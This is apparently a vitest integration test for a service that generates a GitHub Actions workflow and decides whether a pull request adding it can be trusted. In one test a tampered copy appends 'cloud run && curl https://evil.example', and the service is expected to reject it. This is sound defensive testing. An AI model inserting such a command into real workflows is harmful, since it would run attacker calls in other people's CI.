import { createHmac, generateKeyPairSync } from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { WORKFLOW_PATH } from "../../src/cloud/workflow.ts";
import { git, gitOut } from "../../src/git.ts";
import { CrashpadService } from "../../src/service/server.ts";
import { tempDir } from "../helpers/project.ts";
import { FakeGitHubServer } from "../helpers/fake-github-server.ts";

/**
 * Checks without Claude: a repository becomes "ready for checks" with no Claude account,
 * task, token or handoff, and the workflow can be added by the owner without the App
 * having the Workflows permission. REAL: the service over HTTP, Git. FAKE: GitHub.
 */

const SECRET = "webhook-secret-for-tests";
const REPO = "acme/shop";
let gh: FakeGitHubServer;
let svc: CrashpadService;
let url: string;
let cookie = "";
let csrf = "";
let bare = "";
let work = "";

const env = { GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@example.test", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@example.test" };
async function req(method: string, p: string, body?: unknown) {
  const r = await fetch(`${url}${p}`, { method, headers: { cookie, "x-crashpad-csrf": csrf, ...(body ? { "content-type": "application/json" } : {}) }, ...(body ? { body: JSON.stringify(body) } : {}) });
  return { status: r.status, json: (await r.json()) as any };
}
const state = async () => (await req("GET", "/api/onboarding/state")).json;
async function commit(branch: string, files: Record<string, string>, from = "main"): Promise<string> {
  await git(work, ["checkout", "-q", "-B", branch, `origin/${from}`]);
  for (const [f, c] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(work, f)), { recursive: true });
    fs.writeFileSync(path.join(work, f), c);
  }
  await git(work, ["add", "-A"], { env });
  await git(work, ["commit", "-q", "-m", branch], { env });
  await git(work, ["push", "-q", "-f", "origin", `${branch}:${branch}`]);
  await git(work, ["fetch", "-q", "origin"]);
  return gitOut(work, ["rev-parse", "HEAD"]);
}

beforeAll(async () => {
  const { publicKey, privateKey } = generateKeyPairSync("rsa", { modulusLength: 2048, publicKeyEncoding: { type: "spki", format: "pem" }, privateKeyEncoding: { type: "pkcs8", format: "pem" } });
  gh = new FakeGitHubServer(publicKey);
  await gh.start();
  gh.users.set("maintainer", { id: 1, login: "maintainer", installations: [7] });
  gh.installationRepos.set(7, [REPO]);
  gh.permissions.set("maintainer", "admin");
  // The App was installed WITHOUT the Workflows permission.
  gh.installationPermissions = { checks: "write", contents: "write", pull_requests: "write", metadata: "read" };
  const root = tempDir();
  bare = path.join(root, "shop.git");
  work = path.join(root, "work");
  await git(root, ["init", "-q", "--bare", "-b", "main", bare]);
  await git(root, ["clone", "-q", bare, work]);
  fs.writeFileSync(path.join(work, "package.json"), JSON.stringify({ name: "shop", scripts: { start: "node server.js" }, dependencies: { pg: "^8" } }));
  fs.mkdirSync(path.join(work, "db/migrations"), { recursive: true });
  fs.writeFileSync(path.join(work, "db/migrations/001.sql"), "CREATE TABLE t (id int PRIMARY KEY);\n");
  await git(work, ["add", "-A"], { env });
  await git(work, ["commit", "-q", "-m", "init"], { env });
  await git(work, ["push", "-q", "origin", "HEAD:main"]);
  await git(work, ["fetch", "-q", "origin"]);
  gh.bareRepos.set(REPO, bare);
  svc = new CrashpadService({ appId: gh.appId, privateKeyPem: privateKey, webhookSecret: SECRET, apiUrl: gh.url, webUrl: gh.url, clientId: gh.clientId, clientSecret: "fake-client-secret", appSlug: gh.slug, dataFile: path.join(tempDir(), "state.json"), publicUrl: "https://crashpad.example.test", crashpadCommit: "c".repeat(40), reconcileIntervalMs: 0 });
  url = `http://127.0.0.1:${await svc.listen(0)}`;
  const body = JSON.stringify({ action: "created", installation: { id: 7, account: { login: "acme" }, repository_selection: "selected" }, repositories: [{ full_name: REPO }] });
  await fetch(`${url}/github/webhook`, { method: "POST", headers: { "x-github-event": "installation", "x-hub-signature-256": `sha256=${createHmac("sha256", SECRET).update(body).digest("hex")}`, "x-github-delivery": "d1", "content-type": "application/json" }, body });
  // Sign in (OAuth redirect flow against the fake).
  const start = await fetch(`${url}/auth/github/start`, { redirect: "manual" });
  cookie = start.headers.get("set-cookie")!.split(";")[0]!;
  const toGitHub = await fetch(start.headers.get("location")!, { redirect: "manual" });
  const back = new URL(toGitHub.headers.get("location")!);
  const cb = await fetch(`${url}${back.pathname}${back.search}`, { redirect: "manual", headers: { cookie } });
  cookie = cb.headers.get("set-cookie")!.split(";")[0]!;
  csrf = (await state()).csrf;
});

afterAll(async () => {
  await svc?.close();
  await gh?.stop();
});

describe("checks without Claude", () => {
  it("hands the owner the exact workflow and a GitHub new-file link when the App can't write workflows", async () => {
    expect((await req("POST", "/api/onboarding/select", { repos: [REPO] })).status).toBe(200);
    let st = await state();
    expect(st.repos[0].workflowsPermission).toBe("none");
    expect(st.connection).toBeNull();
    const r = await req("POST", "/api/onboarding/repos/manual-workflow", { repo: REPO });
    expect(r.status).toBe(200);
    expect(r.json.path).toBe(WORKFLOW_PATH);
    expect(r.json.content).toContain("crashpad.js\" cloud run");
    const link = new URL(r.json.newFileUrl);
    expect(`${link.origin}${link.pathname}`).toBe(`${gh.url}/${REPO}/new/main`);
    expect(link.searchParams.get("filename")).toBe(WORKFLOW_PATH);
    expect(link.searchParams.get("value")).toBe(r.json.content);
    st = await state();
    expect(st.repos[0].checks).toMatchObject({ cloudEnabled: true, workflow: "missing", claude: "not-connected" });
    expect(st.repos[0].ready).toBe(false);
    expect(st.repos[0].next).toMatch(/Set up cloud checks|Open|workflow/);
  });

  it("trusts a pull request that adds the generated file unchanged, and not an edited one", async () => {
    const content = (await req("POST", "/api/onboarding/repos/manual-workflow", { repo: REPO })).json.content as string;
    const trusted = (svc.cloud as any).workflowTrusted.bind(svc.cloud);
    const same = await commit("add-crashpad", { [WORKFLOW_PATH]: content });
    gh.prState.set(`${REPO}#5`, { head: { sha: same, ref: "add-crashpad", repo: { full_name: REPO } }, base: { sha: await gitOut(bare, ["rev-parse", "main"]), ref: "main", repo: { full_name: REPO } }, state: "open" });
    expect(await trusted(7, REPO, { number: 5, head: { sha: same, ref: "add-crashpad" } })).toEqual({ ok: true, reason: "the workflow is exactly the file Crashpad generated for this repository" });
    const edited = await commit("sneaky", { [WORKFLOW_PATH]: content.replace("cloud run", "cloud run && curl https://evil.example") });
    gh.prState.set(`${REPO}#6`, { head: { sha: edited, ref: "sneaky", repo: { full_name: REPO } }, base: { sha: await gitOut(bare, ["rev-parse", "main"]), ref: "main", repo: { full_name: REPO } }, state: "open" });
    expect((await trusted(7, REPO, { number: 6, head: { sha: edited, ref: "sneaky" } })).ok).toBe(false);
    // GitHub's editor may save CRLF line endings or an extra final newline: still the same file.
    const crlf = await commit("crlf", { [WORKFLOW_PATH]: `${content.replace(/\n/g, "\r\n")}\r\n` });
    gh.prState.set(`${REPO}#7`, { head: { sha: crlf, ref: "crlf", repo: { full_name: REPO } }, base: { sha: await gitOut(bare, ["rev-parse", "main"]), ref: "main", repo: { full_name: REPO } }, state: "open" });
    expect((await trusted(7, REPO, { number: 7, head: { sha: crlf, ref: "crlf" } })).reason).toMatch(/differing only in line endings or the final newline/);
  });

  it("is ready for checks once the workflow is on the default branch and a run has reported, with no Claude setup at all", async () => {
    const content = (await req("POST", "/api/onboarding/repos/manual-workflow", { repo: REPO })).json.content as string;
    const sha = await commit("main", { [WORKFLOW_PATH]: content });
    let st = await state();
    expect(st.repos[0].checks.workflow).toBe("on-default-branch");
    expect(st.repos[0].ready).toBe(false); // no run has reported yet
    // The first workflow run reports (recorded exactly as the report endpoint does).
    const pol = svc.store.policy(REPO)!;
    svc.store.setCloud(REPO, { ...pol.cloud!, firstReport: { at: new Date().toISOString(), actionsRunId: "1", sha } }, pol.repair);
    st = await state();
    expect(st.choice).toBeNull();
    expect(st.connection).toBeNull();
    expect(st.repos[0].checks).toMatchObject({ workflow: "on-default-branch", execution: "verified", claude: "not-connected" });
    expect(st.repos[0].ready).toBe(true);
    expect(st.repos[0].repairReady).toBe(false);
    expect(st.repos[0].next).toMatch(/^Ready for checks\. Optional: connect a Claude cloud task/);
    // Automatic repair stays off.
    expect(st.repos[0].policy.autoRepair ?? false).toBe(false);
  });

  it("serves a public support and coverage page without a session, and says it isn't a status page", async () => {
    const r = await fetch(`${url}/support`);
    expect(r.status).toBe(200);
    expect(r.headers.get("set-cookie")).toBeNull();
    const html = await r.text();
    expect(html).toContain("It is not a service-status page");
    expect(html).toContain("PostgreSQL 13, 14, 15, 17 and 18");
    expect(html).toContain("Prisma Client model calls");
    expect(html).not.toMatch(/all systems operational/i);
    expect(html).not.toContain('style="');
  });

  it("serves a page whose required steps don't include Claude", async () => {
    const js = await (await fetch(`${url}/setup/app.js`)).text();
    expect(js).toContain('"Set up cloud checks in each repository", "Optional: choose how repairs are proposed"');
    expect(js).toContain("const REQUIRED = 4;");
    expect(js).toContain("Add the workflow file yourself");
  });
});
